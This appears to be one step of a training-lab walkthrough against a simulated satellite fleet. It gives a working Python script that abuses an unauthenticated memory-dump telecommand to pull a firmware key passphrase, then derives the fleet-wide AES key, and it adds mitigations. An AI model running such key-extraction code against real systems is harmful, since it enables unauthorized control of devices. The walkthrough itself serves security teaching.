# 04: Key Recovery & Fleet Reuse

> **Position:** jump-host foothold on `satnet`, able to command `sat-alpha` (guide 03). Goal:
> read a secret out of alpha's firmware and realise it unlocks the *entire fleet*.

## Objective

Use the `MEMORY_DUMP` telecommand to read the key passphrase out of `sat-alpha`'s firmware
memory at address `0x2000`, then derive the AES key — the **same key** `sat-bravo` and
`sat-charlie` use, because the fleet ships one firmware build.

---

## Background

`MEMORY_DUMP` (`fn_code 0x04`, args = 4-byte address + 2-byte length) makes the satellite
unicast the requested memory range straight back to whoever asked. Alpha is plaintext, so the
reply comes back readable. The firmware stores the key passphrase at **`0x2000`** (16 bytes).

The dashboard's **Key Provisioning** panel is the tell you could have spotted first: all three
satellites list the identical `key_id` **`FW-2024-R1`**. One key id across the fleet means one
key across the fleet.

---

## Steps

### 1. Dump 16 bytes at 0x2000 and read the reply

The satellite replies to the socket that sent the command, so bind one socket and both send and
receive on it:

```bash
cd /opt
python3 - <<'EOF'
import socket, struct
from ccsds import build_tc
TARGET = ("172.28.2.10", 7001)
args = struct.pack(">IH", 0x2000, 16)          # address=0x2000, length=16
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.bind(("0.0.0.0", 54044))                      # fixed source port to catch the unicast reply
s.settimeout(3)
s.sendto(build_tc(seq=10, fn_code=0x04, args=args), TARGET)
dump, src = s.recvfrom(4096)
print("raw :", dump.hex())
print("ascii:", dump.decode(errors="replace"))
EOF
```
```
raw : 52336c61792d54727573742d32303234
ascii: R3lay-Trust-2024
```

There it is: the firmware key passphrase, **`R3lay-Trust-2024`**.

### 2. Derive the fleet AES key

The firmware turns that passphrase into an AES-128 key with PBKDF2-HMAC-SHA256 (salt
`DARKAPOGEE-SALT`, 100000 iterations). `derive_key()` does exactly the same:

```bash
python3 -c "from ccsds import derive_key; print(derive_key('R3lay-Trust-2024').hex())"
```
```
2e73da74d46488973118a08f689d7624
```

That 16-byte key is what bravo and charlie encrypt their telemetry and *require* on their
telecommand uplink. You now hold it — recovered from the weakest node in the fleet.

### 3. Why this is fleet-wide

Every satellite image bakes in the same `SAT_KEY_PASSPHRASE`. Alpha simply happens to leak it
(plaintext downlink + `MEMORY_DUMP`). Bravo and charlie never transmit it in the clear — they
don't have to, because alpha did it for them. Same passphrase → same `derive_key()` output →
same AES key on all three.

---

## Vulnerability

- **Firmware key exposure:** a secret readable via an unauthenticated `MEMORY_DUMP`.
- **Fleet-wide key reuse:** one passphrase derives one key for the whole constellation, so the
  weakest node's compromise is the whole fleet's compromise.
- **Static KDF parameters:** fixed salt + null IV make the derivation and encryption
  deterministic and replayable.

## Mitigation

| Control | Fix |
|---|---|
| Per-satellite keys | Unique key material per spacecraft; no shared firmware secret |
| No key in readable memory | Store keys in an HSM / secure element; never serve them via a command |
| Lock down MEMORY_DUMP | Authenticate + authorize diagnostics; forbid reads of key regions |
| Per-message IV + rotation | Random IVs, authenticated encryption (AES-GCM), scheduled rekey |

## Real-World Parallel

**Turla APT (2015)** relied on static, reused satellite-uplink keys across many hijacked links —
recover it once, reuse it widely. The same "one key, whole fleet" failure is the heart of Act II.

## Next Step

→ [05_relay_injection_and_privesc.md](05_relay_injection_and_privesc.md): you have the key, but
bravo and charlie aren't on this network. Take the one box that is — `ground-relay` — via
command injection and a writable root cron.
